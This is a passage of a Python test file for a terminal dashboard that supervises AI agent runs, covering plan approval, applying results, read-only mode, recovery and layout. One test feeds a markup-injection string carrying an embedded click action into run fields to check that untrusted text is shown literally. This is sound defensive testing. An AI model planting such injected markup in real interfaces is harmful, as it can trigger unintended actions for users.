            await pilot.pause()
            await self.click(app, pilot, "#orch-send")
            await self.press(app, pilot, "x")
            self.assertIsInstance(app.screen, tui_orch._Confirm)
            self.assertEqual(app.screen.focused.id, "orch-cancel")
            await self.click(app, pilot, "#orch-confirm")
            self.assertEqual(
                self.writes(fake),
                [
                    (
                        "orch_message",
                        {"run_id": run_id, "agent_id": "t1", "text": "Short output."},
                    ),
                    ("orch_stop_agent", {"run_id": run_id, "agent_id": "t1"}),
                ],
            )
            self.assertIn("skipped", text(app, "#orch-head"))

    async def test_pause_resume_and_stop_run(self):
        async with self.dashboard() as (app, pilot, fake, panel):
            await self.press(app, pilot, "space")
            self.assertIn("Paused", text(app, "#orch-head"))
            await self.press(app, pilot, "space", "X")
            await self.click(app, pilot, "#orch-confirm")
            self.assertEqual(
                [action for action, _ in fake.calls],
                ["orch_pause", "orch_resume", "orch_stop"],
            )
            self.assertFalse(app.query_one("#orch-card").display)

    async def test_plan_is_read_and_approved_at_its_revision(self):
        async with self.dashboard("plan") as (app, pilot, fake, panel):
            plan = text(app, "#orch-plan")
            for expected in (
                "Cover the new command",
                "python3 -m pytest -q",
                "uv sync --frozen",
            ):
                self.assertIn(expected, plan)
            await self.press(app, pilot, "a")
            self.assertIsInstance(app.screen, tui_orch._PlanReview)
            self.assertEqual(fake.calls, [])
            await self.page_through(app, pilot)
            await self.click(app, pilot, "#orch-approve")
            self.assertEqual(
                self.writes(fake),
                [
                    (
                        "orch_approve",
                        {"run_id": fake.run_ids[0], "plan_revision": 1},
                    )
                ],
            )
            self.assertFalse(app.query_one("#orch-plan").display)

    async def test_a_changed_plan_cannot_be_approved(self):
        async with self.dashboard("plan") as (app, pilot, fake, panel):
            await self.press(app, pilot, "a")
            run = fake._runs[-1]
            run.view["plan"]["revision"] = 2
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            self.assertTrue(app.screen.query_one("#orch-approve", Button).disabled)
            self.assertIn("plan changed", text(app, ".orch-modal-status"))

    async def test_apply_needs_both_acknowledgements_and_binds_the_head(self):
        async with self.dashboard("ready") as (app, pilot, fake, panel):
            result = text(app, "#orch-result")
            for expected in (
                "scripts/release.sh · script",
                "Unit tests: passed",
                "Requests changes",
                "A missing workspace is not handled.",
                "uncommitted",
            ):
                self.assertIn(expected, result + text(app, "#orch-head"))
            await self.press(app, pilot, "a")
            await self.page_through(app, pilot)
            apply = app.screen.query_one("#orch-apply-confirm", Button)
            self.assertTrue(apply.disabled)
            app.screen.query_one("#orch-ack-flags", Checkbox).value = True
            await pilot.pause()
            self.assertTrue(apply.disabled)
            app.screen.query_one("#orch-ack-findings", Checkbox).value = True
            await pilot.pause()
            self.assertFalse(apply.disabled)
            await self.click(app, pilot, "#orch-apply-confirm")
            self.assertEqual(
                self.writes(fake),
                [
                    (
                        "orch_apply",
                        {
                            "run_id": fake.run_ids[0],
                            "head": "b" * 40,
                            "ack_flags": True,
                            "ack_findings": True,
                        },
                    )
                ],
            )
            self.assertNotIsInstance(app.screen, tui_orch._ApplyReview)

    async def test_failed_runs_give_reasons_and_offer_no_apply(self):
        async with self.dashboard("failed") as (app, pilot, fake, panel):
            self.assertIn(protocol.REASON_TEXT["checks"], text(app, "#orch-head"))
            self.assertIn("on the base commit: passed", text(app, "#orch-result"))
            await self.press(app, pilot, "a")
            self.assertEqual(len(app.screen_stack), 1)
            await self.press(app, pilot, "o")
            self.assertIn("1 failed, 2 passed", text(app, "#orch-pages Static"))
            await self.press(app, pilot, "escape", "D")
            await self.click(app, pilot, "#orch-confirm")
            self.assertEqual(fake.calls[-1][0], "orch_discard")

    async def test_diff_and_transcript_are_read_only_views(self):
        async with self.dashboard("ready") as (app, pilot, fake, panel):
            await self.press(app, pilot, "v")
            self.assertIn("+    summary = summarize()", text(app, "#orch-pages Static"))
            await self.press(app, pilot, "escape", "t")
            self.assertIn("Nothing recorded", text(app, ".orch-modal-status"))
            self.assertEqual(fake.calls, [])

    async def test_transcript_follows_new_entries(self):
        async with self.dashboard() as (app, pilot, fake, panel):
            await self.press(app, pilot, "t")
            pages = app.screen.query_one("#orch-pages")

            def shown():
                return "".join(str(w.content) for w in pages.query(Static))

            self.assertIn("I will add tests", shown())
            fake._say(fake._runs[-1], "t2", "tool", "read tests/test_summary.py")
            app.screen.read()
            await self.settle(app, pilot)
            self.assertIn("read tests/test_summary.py", shown())
            self.assertEqual(shown().count("I will add tests"), 1)
            fake.close()
            await self.refresh(app, pilot, panel)
            self.assertEqual(shown(), "")
            self.assertIn("no longer current", text(app, ".orch-modal-status"))

    async def test_read_only_offers_no_change(self):
        async with self.dashboard(read_only=True) as (app, pilot, fake, panel):
            await self.press(app, pilot, "n", "y", "d", "r", "m", "x", "X", "space")
            self.assertEqual(len(app.screen_stack), 1)
            self.assertEqual(fake.calls, [])
            fake.ensure.assert_not_called()
            self.assertIn("read only", text(app, "#orch-summary"))
            self.assertFalse(app.query_one("#orch-do-new_goal").display)
            self.assertFalse(app.query_one("#orch-answers").query_one("Button").display)

    async def test_untrusted_text_is_shown_literally(self):
        hostile = "[b]x[/] [@click=app.quit]y[/]"
        async with self.dashboard() as (app, pilot, fake, panel):
            run = fake._runs[-1]
            run.view["title"] = hostile
            run.view["summary"] = hostile
            run.view["agents"][1]["latest"] = hostile
            run.view["requests"][0]["resources"] = [hostile]
            run.view["notes"][0]["text"] = hostile + "\n23:59  You → all  message"
            fake._touch(run)
            run.view["summary"] = hostile
            await self.refresh(app, pilot, panel)
            for selector in ("#orch-head", "#orch-question", "#orch-notes"):
                self.assertIn(hostile, text(app, selector))
            table = app.query_one("#orch-agents", DataTable)
            self.assertEqual(str(table.get_row_at(1)[-1]), hostile)
            self.assertEqual(len(text(app, "#orch-notes").split("\n23:59")), 1)

    async def test_an_unknown_flag_category_is_still_shown(self):
        # A newer coordinator may send a category this release does not know.
        with patch.object(protocol, "valid_reply", return_value=True):
            async with self.dashboard("ready") as (app, pilot, fake, panel):
                run = fake._runs[-1]
                run.view["result"]["flags"][0]["category"] = "new-kind"
                fake._touch(run)
                await self.refresh(app, pilot, panel)
                self.assertIn("ci.yml · new-kind", text(app, "#orch-result"))

    async def test_developer_logging_disables_text_entry(self):
        async with self.dashboard() as (app, pilot, fake, panel):
            with patch.object(tui_orch.constants, "DEBUG", True):
                await self.press(app, pilot, "n", "r")
            self.assertEqual(len(app.screen_stack), 1)
            fake.ensure.assert_not_called()

    async def test_coordinator_that_will_not_start_keeps_the_draft(self):
        async with self.dashboard() as (app, pilot, fake, panel):
            panel._drafts[WORKSPACE] = "Still here."
            fake.ensure.side_effect = tui_orch._client().FactoryError("unavailable")
            await self.press(app, pilot, "n")
            self.assertEqual(len(app.screen_stack), 1)
            self.assertIn("not available", text(app, "#notice"))
            fake.ensure.side_effect = None
            await self.press(app, pilot, "n")
            self.assertEqual(
                app.screen.query_one("#orch-goal", TextArea).text, "Still here."
            )

    async def test_every_change_makes_sure_the_coordinator_runs(self):
        async with self.dashboard() as (app, pilot, fake, panel):
            await self.press(app, pilot, "d", "space")
            self.assertEqual(fake.ensure.call_count, 2)
            fake.ensure.side_effect = tui_orch._client().FactoryError("owner-required")
            await self.press(app, pilot, "space")
            self.assertIn("Open the workspace", text(app, "#notice"))
            self.assertEqual(
                [action for action, _ in fake.calls], ["orch_answer", "orch_pause"]
            )

    @needs_recovery
    async def test_recovery_is_offered_only_for_recoverable_runs(self):
        async with self.dashboard() as (app, pilot, fake, panel):
            await self.press(app, pilot, "R")
            self.assertEqual(len(app.screen_stack), 1)
            self.assertFalse(app.query_one("#orch-do-recover").display)
        async with self.dashboard("recover") as (app, pilot, fake, panel):
            run_id = fake.run_ids[0]
            head = text(app, "#orch-head")
            self.assertIn("did not finish cleanly", head)
            self.assertIn("Apply: Recover the unfinished apply first", head)
            self.assertIn(
                "Recover the unfinished apply before", text(app, "#orch-result")
            )
            await self.press(app, pilot, "R")
            self.assertEqual(app.screen.focused.id, "orch-cancel")
            await self.click(app, pilot, "#orch-confirm")
            self.assertEqual(fake.calls, [("orch_recover", {"run_id": run_id})])
            self.assertFalse(app.query_one("#orch-do-recover").display)

    @needs_recovery
    async def test_a_refused_checkout_can_be_applied_again(self):
        async with self.dashboard("ready") as (app, pilot, fake, panel):
            run = fake._runs[-1]
            run.view["result"]["apply"].update(blockers=["checkout"], needs=[])
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            self.assertIn("The last apply was refused.", text(app, "#orch-result"))
            await self.press(app, pilot, "a")
            await self.page_through(app, pilot)
            await self.click(app, pilot, "#orch-apply-confirm")
            self.assertEqual([action for action, _ in fake.calls], ["orch_apply"])

    async def test_every_scenario_renders_at_every_size(self):
        for scenario in SCENARIOS:
            for size in SIZES:
                with self.subTest(scenario=scenario, size=size):
                    async with self.dashboard(scenario, size=size) as (
                        app,
                        pilot,
                        fake,
                        panel,
                    ):
                        width, height = size
                        shown = [
                            button
                            for selector in ("#orch-bar", "#orch-keys")
                            for button in panel.query_one(selector).query(
                                tui_orch._Action
                            )
                            if button.display and button.region.area
                        ]
                        self.assertTrue(shown)
                        for button in shown:
                            self.assertLessEqual(button.region.right, width)
                            self.assertLessEqual(button.region.bottom, height)
                        if scenario == "unavailable":
                            self.assertIn("Linux 7.1", text(app, "#orch-notice"))
                            continue
                        narrow = panel.has_class("-narrow")
                        self.assertEqual(narrow, width == 60)
                        self.assertTrue(app.query_one("#orch-runs").region.area)
                        if narrow:
                            await self.press(app, pilot, "enter")
                            self.assertFalse(app.query_one("#orch-runs").region.area)
                        self.assertTrue(app.query_one("#orch-main").region.area)
                        if panel.run_view(panel._selected)["requests"]:
                            card = app.query_one("#orch-card")
                            if width >= 80:
                                self.assertGreater(card.region.area, 0)
                        if narrow:
                            await self.press(app, pilot, "escape")
                            self.assertTrue(app.query_one("#orch-runs").region.area)


if __name__ == "__main__":
    unittest.main()
